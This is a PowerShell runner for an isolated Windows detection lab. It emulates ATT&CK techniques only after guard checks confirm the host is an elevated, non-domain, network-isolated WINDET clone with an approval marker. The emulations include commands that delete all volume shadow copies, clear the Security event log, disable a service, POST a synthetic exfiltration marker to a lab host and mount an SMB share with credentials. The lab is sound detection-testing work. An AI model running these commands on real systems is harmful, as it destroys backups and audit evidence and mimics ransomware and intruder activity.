# WINDET isolated lab test runner (metadata-only local result).
#
# Run this ONLY in an elevated console in a disposable WINDET-* clone after
# reverting clean-baseline and taking a pre-run snapshot. See
# docs/operations/windows-detonation/lab/README.md.
#
# Guards (all must pass):
#   - elevated administrator
#   - hostname matches WINDET-*
#   - not domain-joined
#   - approval marker C:\windet\lab-authorized.txt exists and is non-empty
#   - no IPv4 default route, and every global IPv4 address is in 10.255.255.0/24
#   - LAB-SVC-01 reachable for the network tests (T1041/T1021.002)
#
# Example:
#   .\Invoke-WindetLabTest.ps1 -Test T1490 -ConfirmIsolatedLab
#   .\Invoke-WindetLabTest.ps1 -Test T1021.002 -ConfirmIsolatedLab
#   .\Invoke-WindetLabTest.ps1 -Test T1041 -ConfirmIsolatedLab
#
# Results are written as JSON under C:\windet\results\ (counts/booleans/UTC
# timestamps only). Raw logs, PCAP, command lines and payloads stay in the lab.

[CmdletBinding()]
param(
    [Parameter(Mandatory = $true)]
    [ValidateSet('T1490', 'T1070.001', 'T1562.001', 'T1041', 'T1021.002')]
    [string]$Test,

    [string]$LabServiceIp = '10.255.255.20',

    [Parameter(Mandatory = $true)]
    [switch]$ConfirmIsolatedLab,

    [string]$AuthorizationFile = 'C:\windet\lab-authorized.txt',

    [string]$SmbUser = 'WINDETLAB\labuser',

    [pscredential]$Credential
)

$ErrorActionPreference = 'Stop'

function Assert-IsolatedLab {
    $identity = [Security.Principal.WindowsIdentity]::GetCurrent()
    $principal = New-Object Security.Principal.WindowsPrincipal($identity)
    if (-not $principal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
        throw 'Refusing: run this script from an elevated (Administrator) console.'
    }

    $computerName = $env:COMPUTERNAME
    if ($computerName -notmatch '^WINDET-[A-Za-z0-9-]+$') {
        throw "Refusing: hostname '$computerName' is not a WINDET-* lab guest."
    }

    $cs = Get-CimInstance -ClassName Win32_ComputerSystem
    if ($cs.PartOfDomain) {
        throw 'Refusing: host is domain-joined; this runner is only for isolated workgroup lab clones.'
    }

    if (-not (Test-Path -LiteralPath $AuthorizationFile -PathType Leaf)) {
        throw "Refusing: approval marker '$AuthorizationFile' not found."
    }
    if ((Get-Item -LiteralPath $AuthorizationFile).Length -le 0) {
        throw "Refusing: approval marker '$AuthorizationFile' is empty."
    }

    $defaultRoutes = @(Get-NetRoute -AddressFamily IPv4 -DestinationPrefix '0.0.0.0/0' -ErrorAction SilentlyContinue)
    if ($defaultRoutes.Count -gt 0) {
        throw 'Refusing: an IPv4 default route exists; the lab guest must have no gateway or production route.'
    }

    $addresses = @(Get-NetIPAddress -AddressFamily IPv4 -ErrorAction Stop | Where-Object {
        $_.IPAddress -notlike '127.*' -and $_.IPAddress -notlike '169.254.*'
    })
    if ($addresses.Count -eq 0) {
        throw 'Refusing: no global IPv4 address found; set the isolated static address first.'
    }
    foreach ($address in $addresses) {
        if ($address.IPAddress -notlike '10.255.255.*') {
            throw "Refusing: non-lab IPv4 address $($address.IPAddress) on $($address.InterfaceAlias)."
        }
    }

    if ($LabServiceIp -notmatch '^10\.255\.255\.(25[0-5]|2[0-4][0-9]|1[0-9]{2}|[1-9]?[0-9])$') {
        throw "Refusing: LAB-SVC-01 address '$LabServiceIp' is not in 10.255.255.0/24."
    }

    Write-Host "Isolated-lab guards passed on $computerName (lab IPs: $(($addresses | ForEach-Object { $_.IPAddress }) -join ', '))."
}

function Assert-LabServicePort {
    param([int]$Port)
    if (-not (Test-NetConnection -ComputerName $LabServiceIp -Port $Port -InformationLevel Quiet -WarningAction SilentlyContinue)) {
        throw "LAB-SVC-01 is not reachable at $LabServiceIp`:$Port; start and provision it first."
    }
}

try {
    Assert-IsolatedLab

    $started = (Get-Date).ToUniversalTime()
    $outcome = 'completed'
    $errorMessage = $null
    $details = [ordered]@{}

    try {
        switch ($Test) {
            'T1490' {
                $shadowsBefore = @(Get-CimInstance -ClassName Win32_ShadowCopy -ErrorAction SilentlyContinue)
                if ($shadowsBefore.Count -eq 0) {
                    $shadowClass = [wmiclass]'root\cimv2:Win32_ShadowCopy'
                    $createResult = $shadowClass.Create('C:\', 'ClientAccessible')
                    if ([int]$createResult.ReturnValue -ne 0) {
                        throw "Win32_ShadowCopy.Create returned $($createResult.ReturnValue)"
                    }
                }
                $shadowsAfterCreate = @(Get-CimInstance -ClassName Win32_ShadowCopy -ErrorAction SilentlyContinue)
                & vssadmin.exe delete shadows /all /quiet | Out-Null
                if ($LASTEXITCODE -ne 0) {
                    throw "vssadmin delete shadows exited $LASTEXITCODE"
                }
                $shadowsAfterDelete = @(Get-CimInstance -ClassName Win32_ShadowCopy -ErrorAction SilentlyContinue)
                if ($shadowsAfterDelete.Count -ne 0) {
                    throw "Shadow copies remain after delete: $($shadowsAfterDelete.Count)"
                }
                $details = [ordered]@{
                    shadowCopiesBefore    = $shadowsBefore.Count
                    shadowCopiesAfterCreate = $shadowsAfterCreate.Count
                    shadowCopiesAfterDelete = $shadowsAfterDelete.Count
                    preexistingShadows    = ($shadowsBefore.Count -gt 0)
                }
            }

            'T1070.001' {
                # Clearing the Security log generates event 1102; remote forwarding
                # or the lab sensor must capture it BEFORE this runs.
                & wevtutil.exe cl Security
                if ($LASTEXITCODE -ne 0) {
                    throw "wevtutil cl Security exited $LASTEXITCODE"
                }
                $details = [ordered]@{
                    securityEventLogCleared = $true
                }
            }

            'T1562.001' {
                # Disposable clone only: stop and disable the Print Spooler service.
                $serviceName = 'Spooler'
                $service = Get-Service -Name $serviceName -ErrorAction Stop
                if ($service.Status -ne 'Stopped') {
                    Stop-Service -Name $serviceName -Force -ErrorAction Stop
                }
                Set-Service -Name $serviceName -StartupType Disabled -ErrorAction Stop
                $service.Refresh()
                $cimService = Get-CimInstance -ClassName Win32_Service -Filter "Name='$serviceName'"
                $details = [ordered]@{
                    serviceStopped = ($service.Status -eq 'Stopped')
                    startupType    = [string]$cimService.StartMode
                }
            }

            'T1041' {
                Assert-LabServicePort -Port 80
                $marker = 'WINDET-SYNTHETIC-EXFIL-' + [guid]::NewGuid().ToString('N')
                $bytesSent = [Text.Encoding]::UTF8.GetByteCount($marker)
                $response = Invoke-WebRequest -Uri "http://$LabServiceIp/exfil" -Method Post `
                    -Body $marker -ContentType 'text/plain' -UseBasicParsing -TimeoutSec 15
                $dnsResolved = $false
                try {
                    $dns = Resolve-DnsName -Name 'exfil.windet.test' -Server $LabServiceIp -Type A -DnsOnly -ErrorAction Stop
                    if ($dns) { $dnsResolved = $true }
                } catch {
                    $dnsResolved = $false
                }
                $details = [ordered]@{
                    httpStatus          = [int]$response.StatusCode
                    syntheticBytesSent  = $bytesSent
                    dnsQueryResolved    = $dnsResolved
                }
            }

            'T1021.002' {
                Assert-LabServicePort -Port 445
                if (-not $Credential) {
                    $Credential = Get-Credential -UserName $SmbUser -Message "Synthetic WINDETLAB lab credential for $SmbUser (from LAB-SVC-01 /etc/windet-lab/smb-credentials.txt)"
                }
                $driveName = 'WINDETLAB'
                if (Get-PSDrive -Name $driveName -ErrorAction SilentlyContinue) {
                    Remove-PSDrive -Name $driveName -Force -ErrorAction SilentlyContinue
                }
                $shareRoot = "\\$LabServiceIp\windet-lab"
                try {
                    $null = New-PSDrive -Name $driveName -PSProvider FileSystem -Root $shareRoot -Credential $Credential -ErrorAction Stop
                    $entries = @(Get-ChildItem -Path ($driveName + ':\') -Force -ErrorAction Stop)
                    $markerPath = Join-Path ($driveName + ':\') 'windet-lab-access-marker.txt'
                    Set-Content -Path $markerPath -Value 'synthetic lab access marker' -Encoding ASCII -ErrorAction Stop
                    $writeVerified = Test-Path -Path $markerPath
                    Remove-Item -Path $markerPath -Force -ErrorAction SilentlyContinue
                    $details = [ordered]@{
                        shareReachable = $true
                        entryCount     = $entries.Count
                        writeVerified  = [bool]$writeVerified
                    }
                } finally {
                    if (Get-PSDrive -Name $driveName -ErrorAction SilentlyContinue) {
                        Remove-PSDrive -Name $driveName -Force -ErrorAction SilentlyContinue
                    }
                }
            }
        }
    } catch {
        $outcome = 'failed'
        $errorMessage = $_.Exception.Message
    }

    $finished = (Get-Date).ToUniversalTime()
    $resultsDir = 'C:\windet\results'
    if (-not (Test-Path -LiteralPath $resultsDir)) {
        New-Item -ItemType Directory -Path $resultsDir -Force | Out-Null
    }
    $stamp = $finished.ToString('yyyyMMddTHHmmssZ')
    $result = [ordered]@{
        schema       = 'windet.lab-test-run/v1'
        test         = $Test
        behaviourId  = $Test
        host         = $env:COMPUTERNAME
        labServiceIp = $LabServiceIp
        synthetic    = $true
        startedAt    = $started.ToString('yyyy-MM-ddTHH:mm:ssZ')
        finishedAt   = $finished.ToString('yyyy-MM-ddTHH:mm:ssZ')
        outcome      = $outcome
        details      = $details
        error        = $errorMessage
    }
    $resultPath = Join-Path $resultsDir (($Test -replace '\.', '-') + '-' + $stamp + '.json')
    $result | ConvertTo-Json -Depth 6 | Set-Content -Path $resultPath -Encoding UTF8

    if ($outcome -ne 'completed') {
        Write-Host "Test $Test failed; local result written to $resultPath"
        throw $errorMessage
    }
    Write-Host "Test $Test completed. Local metadata-only result: $resultPath"
    Write-Host 'Fill the matching template in docs/operations/windows-detonation/lab/validation-templates/ after reviewing telemetry; do not copy raw logs or paths into OpenGRC.'
} catch {
    Write-Error $_.Exception.Message
    exit 1
}
